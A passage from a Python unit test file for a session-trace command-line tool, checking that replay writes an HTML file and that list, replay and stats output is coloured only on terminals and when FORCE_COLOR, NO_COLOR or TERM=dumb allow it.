        args = build_parser().parse_args(
            ["--trace-dir", self.trace_dir, "replay", PACE_SESSION, "--format", "html"]
        )
        cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as work:
            os.chdir(work)
            try:
                with patch("sys.stdout", new_callable=io.StringIO):
                    self.assertEqual(cmd_replay(args), 0)
                self.assertEqual(os.listdir(work), [f"session-{PACE_SESSION[:12]}.html"])
            finally:
                os.chdir(cwd)


class TestColourOnlyWhereItShows(_PaceStore):
    """list, replay, the stats summary and the --verbose events colour their
    text only where style.colour_enabled allows it. Elsewhere they write the
    same text without the codes."""

    def outputs(self, stream):
        """Return what list, replay and stats write to a new *stream*, and
        what _print_live_event writes to a new *stream* as stderr."""
        streams = {name: stream() for name in ("list", "replay", "stats", "verbose event")}
        list_sessions(self.store, out=streams["list"])
        replay_session(self.store, PACE_SESSION, out=streams["replay"])
        args = build_parser().parse_args(["--trace-dir", self.trace_dir, "stats", PACE_SESSION])
        with patch("sys.stdout", streams["stats"]):
            self.assertEqual(cmd_stats(args), 0)
        with patch("sys.stderr", streams["verbose event"]):
            _print_live_event(self.store.load_events(PACE_SESSION)[-1])
        return {name: out.getvalue() for name, out in streams.items()}

    def test_a_pipe_or_a_file_gets_no_colour(self):
        with _colour_env():
            outputs = self.outputs(io.StringIO)
        for name, text in outputs.items():
            with self.subTest(name):
                self.assertIn("error", text.lower())
                self.assertNotIn("\x1b", text)

    def test_force_color_keeps_the_colour_it_always_had(self):
        with _colour_env():
            plain = self.outputs(io.StringIO)
        with _colour_env(FORCE_COLOR="1"):
            coloured = self.outputs(io.StringIO)
        for name in plain:
            with self.subTest(name):
                self.assertIn("\x1b", coloured[name])
                self.assertEqual(_escapes.strip_colors(coloured[name]), plain[name])
        self.assertIn(f"\n{C.BOLD}Captured Sessions{C.RESET}\n", coloured["list"])
        self.assertIn(f"{C.RED}   1{C.RESET}\n", coloured["list"])
        self.assertIn(f"{C.BOLD}Session Summary{C.RESET}", coloured["replay"])
        self.assertIn(f"{C.RED}{C.BOLD}error{C.RESET} {C.RED}Bash{C.RESET}", coloured["replay"])
        self.assertIn(f"{C.BOLD}Session Summary{C.RESET}", coloured["stats"])
        self.assertIn(f"{C.RED}{C.BOLD}error{C.RESET}", coloured["verbose event"])

    @unittest.skipIf(os.name == "nt", "a Windows console needs virtual terminal processing")
    def test_a_terminal_gets_colour_unless_no_color_is_set(self):
        with _colour_env(FORCE_COLOR="1"):
            forced = self.outputs(io.StringIO)
        with _colour_env():
            terminal = self.outputs(_TTY)
        with _colour_env(NO_COLOR="1"):
            no_color = self.outputs(_TTY)
        with _colour_env(TERM="dumb"):
            dumb = self.outputs(_TTY)
        for name in forced:
            with self.subTest(name):
                self.assertEqual(terminal[name], forced[name])
                self.assertEqual(no_color[name], _escapes.strip_colors(forced[name]))
                self.assertEqual(dumb[name], _escapes.strip_colors(forced[name]))


if __name__ == "__main__":
    unittest.main()
